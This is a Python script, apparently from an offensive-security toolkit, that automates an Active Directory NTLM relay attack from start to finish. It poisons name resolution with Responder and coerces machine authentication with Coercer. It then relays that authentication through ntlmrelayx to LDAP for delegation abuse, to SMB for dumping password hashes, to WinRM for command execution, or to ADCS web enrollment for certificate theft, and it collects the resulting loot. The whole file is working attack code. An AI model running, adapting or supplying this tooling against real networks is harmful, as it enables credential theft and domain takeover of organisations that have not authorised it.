#!/usr/bin/env python3
"""Relay listener orchestration for the WinBox/AD relay golden path.

One coercion can only be relayed while a listener owns the capture port.
Responder's own SMB/HTTP servers must therefore be Off: it poisons names to
the relay address, while ``ntlmrelayx`` binds the attacker reachability
address and owns 445 (or 80 for ADCS ESC8). Coercion is aimed at that relay
address, never at a loopback default or at a Responder listener.

All state lives under ``sessions/relay/<mode>_<target>/``:

* ``listener.json`` — live listener plan (written by ``start``).
* ``ntlmrelayx.log`` / ``responder.log`` — child output.
* ``capture.json`` — final oracle with ``status`` and ``capture``.
* ``captured.flag`` — only written when the relay log carries a typed
  success marker.

Subcommands are deliberately separate so a chain can start the listener,
coerce authentication, then collect with an artifact gate between steps;
``run`` composes them for standalone exploit specs.
"""

from __future__ import annotations

import argparse
import ipaddress
import json
import os
import re
import shutil
import signal
import subprocess
import sys
import time
from collections.abc import Callable
from datetime import UTC, datetime
from pathlib import Path
from typing import Any

BASE_DIR = Path(__file__).resolve().parent.parent
DEFAULT_SESSIONS = BASE_DIR / "sessions"
DEFAULT_WAIT_SEC = 120
POLL_SEC = 0.5
DEFAULT_ADCS_TEMPLATE = "DomainController"
DEFAULT_INTERFACE = "eth0"
_TARGET_RE = re.compile(r"\A[A-Za-z0-9_.-]{1,64}\Z")
_SERVER_KEYS = (
    "SQL",
    "SMB",
    "QUIC",
    "RDP",
    "Kerberos",
    "FTP",
    "POP",
    "SMTP",
    "IMAP",
    "HTTP",
    "HTTPS",
    "DNS",
    "LDAP",
    "DCERPC",
    "WINRM",
    "SNMP",
    "MQTT",
    "MYSQL",
)
_POISONERS = ("LLMNR", "NBTNS", "MDNS")
_DISABLED_SERVERS = (
    "--no-http-server",
    "--no-wcf-server",
    "--no-raw-server",
    "--no-rpc-server",
    "--no-mssql-server",
    "--no-rdp-server",
    "--no-winrm-server",
)
_DISABLED_ADCS_SERVERS = (
    "--no-smb-server",
    "--no-wcf-server",
    "--no-raw-server",
    "--no-rpc-server",
    "--no-mssql-server",
    "--no-rdp-server",
    "--no-winrm-server",
)
_MODE_SPECS: dict[str, dict[str, Any]] = {
    "ldap": {
        "url": "ldap://{dc_ip}",
        "extra": ["--delegate-access"],
        "markers": (
            "Delegation rights modified successfully!",
            "Delegation rights modified succesfully!",
            "Computer account created successfully",
        ),
    },
    "smb": {
        "url": "smb://{dc_ip}",
        "extra": ["-smb2support"],
        "markers": ("Administrator:500:", "aad3b435b51404ee", "Executed specified command on host"),
    },
    "winrm": {
        "url": "http://{dc_ip}@5985/wsman",
        "extra": ["-c", "whoami"],
        "markers": ("Executed specified command on host", "NT AUTHORITY\\SYSTEM"),
    },
    "adcs": {
        "url": "http://{ca_ip}/certsrv/certfnsh.asp",
        "extra": ["--adcs", "--template", "{template}"],
        "markers": ("Certificate saved in", "GOT CERTIFICATE", "Successfully requested certificate"),
    },
}


def _payload() -> dict[str, Any]:
    """Return the live payload configuration, or an empty mapping."""
    try:
        from core.config import load_payload

        return dict(load_payload() or {})
    except Exception:
        return {}


def validate_ip(value: str, label: str, *, allow_loopback: bool = True) -> str:
    """Validate an IPv4 literal and reject loopback relay addresses.

    Args:
        value: Candidate address.
        label: Field name used in error text.
        allow_loopback: Whether loopback is acceptable for this field.

    Returns:
        The normalized address string.

    Raises:
        ValueError: When the value is not IPv4 or is a loopback relay.
    """
    try:
        address = ipaddress.IPv4Address(str(value or "").strip())
    except (ipaddress.AddressValueError, ValueError) as exc:
        raise ValueError(f"{label} must be an IPv4 address, got {value!r}") from exc
    if not allow_loopback and address.is_loopback:
        raise ValueError(f"{label} must be reachable from the target; loopback cannot receive relayed auth")
    return str(address)


def validate_target(value: str) -> str:
    """Validate a target label used as an artefact directory name."""
    target = str(value or "").strip()
    if not _TARGET_RE.match(target):
        raise ValueError(f"invalid target label {target!r}")
    return target


def state_dir(sessions_dir: Path | str, mode: str, rhost: str) -> Path:
    """Return the per-(mode, target) relay state directory."""
    if mode not in _MODE_SPECS:
        raise ValueError(f"unknown relay mode {mode!r}")
    return Path(sessions_dir) / "relay" / f"{mode}_{validate_target(rhost)}"


def target_url(mode: str, dc_ip: str, ca_ip: str, template: str) -> str:
    """Return the relay destination URL for one mode."""
    if mode not in _MODE_SPECS:
        raise ValueError(f"unknown relay mode {mode!r}")
    return _MODE_SPECS[mode]["url"].format(dc_ip=dc_ip, ca_ip=ca_ip, template=template)


def relay_argv(
    mode: str,
    relay_ip: str,
    target_file: Path,
    sessions_dir: Path,
    template: str,
    loot_dir: Path | None = None,
) -> list[str]:
    """Build the ``ntlmrelayx`` argv with real (verified) server flags.

    The catalogue previously passed ``--no-wsman-server`` and
    ``--no-ldap-server``; neither exists, so the relay died on argparse
    before any listener bound. LDAP/SMB/WinRM keep the SMB listener on 445;
    ADCS ESC8 keeps HTTP on 80 and disables SMB.
    """
    disabled = _DISABLED_ADCS_SERVERS if mode == "adcs" else _DISABLED_SERVERS
    output_dir = loot_dir or (sessions_dir / "relay" / "loot")
    argv = [
        "impacket-ntlmrelayx",
        "-ip",
        relay_ip,
        "-tf",
        str(target_file),
        "-of",
        str(output_dir),
        *disabled,
    ]
    argv.extend(str(item).format(template=template) for item in _MODE_SPECS[mode]["extra"])
    return argv


def responder_config_text(text: str) -> str:
    """Return a Responder config with all rogue servers Off.

    Poisoners stay On so LLMNR/NBT-NS answers point at the relay, but no
    SMB/HTTP/HTTPS/DNS/LDAP server competes for the capture port.
    """
    result = str(text or "")
    for key in _SERVER_KEYS:
        result = re.sub(rf"(?mi)^(\s*{re.escape(key)}\s*=\s*).*$", r"\1Off", result)
    for key in _POISONERS:
        result = re.sub(rf"(?mi)^(\s*{re.escape(key)}\s*=\s*).*$", r"\1On", result)
    return result


def find_responder_dir() -> Path | None:
    """Locate the installed Responder package through its launcher."""
    launcher = shutil.which("responder")
    if not launcher:
        return None
    launcher_path = Path(launcher).resolve()
    candidates: list[Path] = []
    try:
        text = launcher_path.read_text(encoding="utf-8", errors="replace")
        match = re.search(r"(?m)^\s*cd\s+([^\s'\"#]+)", text)
        if match:
            candidates.append(Path(match.group(1)))
    except OSError:
        pass
    candidates.extend(
        (
            launcher_path.parent,
            launcher_path.parent.parent / "share" / "responder",
            Path(sys.prefix) / "share" / "responder",
        )
    )
    for candidate in candidates:
        if (candidate / "Responder.py").is_file() and (candidate / "Responder.conf").is_file():
            return candidate
    return None


def _loot_files(loot_dir: Path | str | None, since_epoch: float = 0.0) -> list[Path]:
    """Return non-empty relay artefacts written after the listener started."""
    if not loot_dir:
        return []
    root = Path(loot_dir)
    if not root.is_dir():
        return []
    found: list[Path] = []
    for path in root.rglob("*"):
        try:
            if not path.is_file() or path.stat().st_size <= 0:
                continue
            if since_epoch and path.stat().st_mtime < since_epoch:
                continue
        except OSError:
            continue
        found.append(path)
    return sorted(found)


def evaluate_capture(
    mode: str,
    log_text: str,
    loot_dir: Path | str | None = None,
    since_epoch: float = 0.0,
) -> bool:
    """Return True when the relay produced loot or an exact success line.

    Loot under ``-of`` is the primary oracle. Startup warnings that merely
    contain words like ``delegation`` or ``certificate`` must not pass.
    """
    if mode not in _MODE_SPECS:
        return False
    if _loot_files(loot_dir, since_epoch):
        return True
    lowered = str(log_text or "").lower()
    return any(str(marker).lower() in lowered for marker in _MODE_SPECS[mode]["markers"])


def _spawn(argv: list[str], log_path: Path, cwd: Path | None = None):
    """Start a child in its own process group, logging both streams."""
    handle = log_path.open("a", encoding="utf-8")
    process = subprocess.Popen(
        argv,
        stdout=handle,
        stderr=subprocess.STDOUT,
        cwd=str(cwd) if cwd else None,
        start_new_session=True,
    )
    process._lazyown_handle = handle  # type: ignore[attr-defined]
    return process


def stop_pids(pids: list[int]) -> None:
    """Terminate a listener process group, escalating to SIGKILL."""
    for pid in pids:
        try:
            os.killpg(os.getpgid(int(pid)), signal.SIGTERM)
        except (ProcessLookupError, PermissionError, OSError):
            try:
                os.kill(int(pid), signal.SIGTERM)
            except (ProcessLookupError, PermissionError, OSError):
                continue
    time.sleep(POLL_SEC)
    for pid in pids:
        try:
            os.killpg(os.getpgid(int(pid)), signal.SIGKILL)
        except (ProcessLookupError, PermissionError, OSError):
            continue


def _pid_alive(pid: int) -> bool:
    """Return True when a listener pid still exists."""
    try:
        os.kill(int(pid), 0)
    except (ProcessLookupError, PermissionError, OSError):
        return False
    return True


def write_state(directory: Path, state: dict[str, Any]) -> Path:
    """Persist the listener plan under its state directory."""
    directory.mkdir(parents=True, exist_ok=True)
    path = directory / "listener.json"
    path.write_text(json.dumps(state, indent=2, sort_keys=True) + "\n", encoding="utf-8")
    return path


def read_state(directory: Path) -> dict[str, Any]:
    """Read a listener plan, returning an empty mapping when unusable."""
    try:
        data = json.loads((directory / "listener.json").read_text(encoding="utf-8"))
    except (OSError, ValueError, TypeError):
        return {}
    return data if isinstance(data, dict) else {}


def start(
    mode: str,
    rhost: str,
    relay_ip: str,
    dc_ip: str,
    ca_ip: str,
    template: str,
    interface: str,
    sessions_dir: Path | str = DEFAULT_SESSIONS,
    spawn: Callable = _spawn,
) -> dict[str, Any]:
    """Start Responder poisoner plus the relay listener and write its plan.

    Args:
        mode: One of ldap, smb, winrm, adcs.
        rhost: Target label for artefact naming.
        relay_ip: Attacker address reachable from the target.
        dc_ip: Domain controller used by LDAP/SMB/WinRM relay modes.
        ca_ip: ADCS web-enrollment host used by the adcs mode.
        template: Certificate template requested by the adcs mode.
        interface: Interface Responder poisons on.
        sessions_dir: Session artefacts root.
        spawn: Child-process factory (injectable for tests).

    Returns:
        The persisted listener plan.
    """
    directory = state_dir(sessions_dir, mode, rhost)
    existing = read_state(directory)
    if existing:
        return existing
    directory.mkdir(parents=True, exist_ok=True)
    sessions = Path(sessions_dir)
    url = target_url(mode, dc_ip, ca_ip, template)
    targets = directory / "targets.txt"
    targets.write_text(url + "\n", encoding="utf-8")
    loot_dir = directory / "loot"
    argv = relay_argv(mode, relay_ip, targets, sessions, template, loot_dir=loot_dir)
    relay_log = directory / "ntlmrelayx.log"
    started_epoch = time.time()
    log_offset = relay_log.stat().st_size if relay_log.is_file() else 0
    pids: list[int] = []
    processes: list[Any] = []
    process = spawn(argv, relay_log)
    pids.append(int(getattr(process, "pid", 0)))
    processes.append(process)
    responder_copy = ""
    responder_log = directory / "responder.log"
    package = find_responder_dir()
    if package is None:
        responder_log.write_text(
            "SKIP responder: launcher or package not found; ntlmrelayx still owns the capture port\n",
            encoding="utf-8",
        )
    else:
        copy = sessions / "relay" / f"_responder_{mode}_{validate_target(rhost)}"
        shutil.copytree(package, copy, dirs_exist_ok=True)
        config = copy / "Responder.conf"
        config.write_text(responder_config_text(config.read_text(encoding="utf-8", errors="replace")), encoding="utf-8")
        responder_process = spawn(
            [sys.executable, str(copy / "Responder.py"), "-I", interface, "-e", relay_ip, "-v"],
            responder_log,
            cwd=copy,
        )
        pids.append(int(getattr(responder_process, "pid", 0)))
        processes.append(responder_process)
        responder_copy = str(copy)
    state = {
        "mode": mode,
        "target": rhost,
        "relay_ip": relay_ip,
        "target_url": url,
        "pids": [pid for pid in pids if pid > 0],
        "relay_log": str(relay_log),
        "responder_log": str(responder_log),
        "responder_copy": responder_copy,
        "loot_dir": str(loot_dir),
        "log_offset": log_offset,
        "started_epoch": started_epoch,
        "started_at": datetime.now(UTC).strftime("%Y-%m-%dT%H:%M:%SZ"),
    }
    write_state(directory, state)
    return state


def coerce(
    rhost: str,
    relay_ip: str,
    sessions_dir: Path | str = DEFAULT_SESSIONS,
    runner: Callable = subprocess.run,
) -> bool:
    """Coerce machine authentication into the relay listener."""
    directory = state_dir(sessions_dir, "ldap", rhost)
    directory.mkdir(parents=True, exist_ok=True)
    log = directory / "coerce.log"
    for binary in ("Coercer", "coercer"):
        if not shutil.which(binary):
            continue
        argv = [binary, "coerce", "--target", rhost, "--lhost", relay_ip, "--lport", "445"]
        completed = runner(argv, capture_output=True, text=True, timeout=240, check=False)
        log.write_text(
            str(getattr(completed, "stdout", "") or "") + "\n" + str(getattr(completed, "stderr", "") or ""),
            encoding="utf-8",
        )
        return int(getattr(completed, "returncode", 1)) == 0
    log.write_text("SKIP Coercer: binary not installed; no authentication was coerced\n", encoding="utf-8")
    return False


def collect(
    mode: str,
    rhost: str,
    sessions_dir: Path | str = DEFAULT_SESSIONS,
    wait_sec: int = DEFAULT_WAIT_SEC,
    sleeper: Callable = time.sleep,
    stopper: Callable = stop_pids,
) -> dict[str, Any]:
    """Wait for a typed relay marker, persist the oracle, stop listeners."""
    directory = state_dir(sessions_dir, mode, rhost)
    state = read_state(directory)
    if not state:
        raise ValueError(f"no listener state under {directory}; run start first")
    log_path = Path(state.get("relay_log", "") or directory / "ntlmrelayx.log")
    loot_dir = Path(state.get("loot_dir", "") or directory / "loot")
    since_epoch = float(state.get("started_epoch", 0) or 0)
    log_offset = int(state.get("log_offset", 0) or 0)
    deadline = time.monotonic() + max(0, int(wait_sec))
    success = False
    while True:
        text = ""
        if log_path.is_file():
            try:
                with log_path.open("rb") as handle:
                    handle.seek(max(0, log_offset))
                    text = handle.read().decode("utf-8", errors="replace")
            except OSError:
                text = ""
        if evaluate_capture(mode, text, loot_dir, since_epoch):
            success = True
            break
        pids = [int(pid) for pid in state.get("pids", []) if str(pid).isdigit()]
        if pids and not any(_pid_alive(pid) for pid in pids):
            break
        if time.monotonic() >= deadline:
            break
        sleeper(POLL_SEC)
    finished = datetime.now(UTC).strftime("%Y-%m-%dT%H:%M:%SZ")
    capture = {
        "status": "success" if success else "no_capture",
        "capture": success,
        "mode": mode,
        "target": rhost,
        "target_url": str(state.get("target_url", "")),
        "relay_ip": str(state.get("relay_ip", "")),
        "markers": list(_MODE_SPECS[mode]["markers"]),
        "loot": [str(path) for path in _loot_files(loot_dir, since_epoch)],
        "log": str(log_path),
        "finished_at": finished,
    }
    (directory / "capture.json").write_text(json.dumps(capture, indent=2, sort_keys=True) + "\n", encoding="utf-8")
    if success:
        (directory / "captured.flag").write_text(finished + "\n", encoding="utf-8")
    else:
        (directory / "captured.flag").unlink(missing_ok=True)
    stopper([int(pid) for pid in state.get("pids", []) if str(pid).isdigit()])
    copy = str(state.get("responder_copy", "") or "")
    if copy:
        shutil.rmtree(copy, ignore_errors=True)
    (directory / "listener.json").unlink(missing_ok=True)
    return capture


def report(mode: str, rhost: str, sessions_dir: Path | str = DEFAULT_SESSIONS) -> dict[str, Any]:
    """Read and print the relay capture oracle without side effects."""
    path = state_dir(sessions_dir, mode, rhost) / "capture.json"
    data = json.loads(path.read_text(encoding="utf-8"))
    if not isinstance(data, dict):
        raise ValueError(f"invalid capture oracle at {path}")
    if data.get("status") == "success":
        print(f"RELAY SUCCESS {mode} {data.get('target_url', '')}")
    else:
        print(f"NO CAPTURE {mode} {data.get('target_url', '')}")
    print(f"Oracle: {path}")
    return data


def run(
    mode: str,
    rhost: str,
    relay_ip: str,
    dc_ip: str,
    ca_ip: str,
    template: str,
    interface: str,
    sessions_dir: Path | str = DEFAULT_SESSIONS,
    wait_sec: int = DEFAULT_WAIT_SEC,
    do_coerce: bool = True,
) -> dict[str, Any]:
    """Compose start, coercion and collection for a standalone relay spec."""
    directory = state_dir(sessions_dir, mode, rhost)
    if not read_state(directory):
        start(mode, rhost, relay_ip, dc_ip, ca_ip, template, interface, sessions_dir=sessions_dir)
    if do_coerce and not (directory / "coerce.log").exists():
        coerce(rhost, relay_ip, sessions_dir=sessions_dir)
    collect(mode, rhost, sessions_dir=sessions_dir, wait_sec=wait_sec)
    return report(mode, rhost, sessions_dir=sessions_dir)


def main() -> None:
    """CLI: start | coerce | collect | report | run."""
    parser = argparse.ArgumentParser(description="Relay capture oracle for coercion-to-relay chains")
    sub = parser.add_subparsers(dest="cmd", required=True)
    defaults = _payload()
    for command in ("start", "coerce", "collect", "report", "run"):
        item = sub.add_parser(command)
        item.add_argument("--mode", choices=sorted(_MODE_SPECS), required=True)
        item.add_argument("--rhost", default="")
        item.add_argument("--relay-ip", default="")
        item.add_argument("--dc-ip", default=str(defaults.get("dc_ip", "") or ""))
        item.add_argument("--ca-ip", default="")
        item.add_argument("--template", default=str(defaults.get("template_name", "") or DEFAULT_ADCS_TEMPLATE))
        item.add_argument("--interface", default=str(defaults.get("device", "") or DEFAULT_INTERFACE))
        item.add_argument("--sessions-dir", default=str(DEFAULT_SESSIONS))
        item.add_argument("--wait", type=int, default=DEFAULT_WAIT_SEC)
        item.add_argument("--no-coerce", action="store_true", help="run: collect an externally coerced listener")
    args = parser.parse_args()
    try:
        rhost = validate_target(args.rhost)
        if args.cmd in ("start", "coerce", "run"):
            relay_ip = validate_ip(
                args.relay_ip or str(defaults.get("winbox_relay_ip", "") or ""),
                "relay-ip",
                allow_loopback=False,
            )
        else:
            relay_ip = ""
        dc_ip = validate_ip(args.dc_ip or rhost, "dc-ip") if args.cmd in ("start", "run") else ""
        ca_ip = validate_ip(args.ca_ip or rhost, "ca-ip") if args.cmd in ("start", "run") else ""
    except ValueError as exc:
        print(f"ERROR: {exc}", file=sys.stderr)
        raise SystemExit(2) from exc
    if args.cmd == "start":
        start(args.mode, rhost, relay_ip, dc_ip, ca_ip, args.template, args.interface, args.sessions_dir)
    elif args.cmd == "coerce":
        ok = coerce(rhost, relay_ip, args.sessions_dir)
        raise SystemExit(0 if ok else 1)
    elif args.cmd == "collect":
        capture = collect(args.mode, rhost, args.sessions_dir, args.wait)
        raise SystemExit(0 if capture.get("capture") else 1)
    elif args.cmd == "report":
        capture = report(args.mode, rhost, args.sessions_dir)
        raise SystemExit(0 if capture.get("status") == "success" else 1)
    else:
        capture = run(
            args.mode,
            rhost,
            relay_ip,
            dc_ip,
            ca_ip,
            args.template,
            args.interface,
            sessions_dir=args.sessions_dir,
            wait_sec=args.wait,
            do_coerce=not args.no_coerce,
        )
        raise SystemExit(0 if capture.get("status") == "success" else 1)


if __name__ == "__main__":
    main()
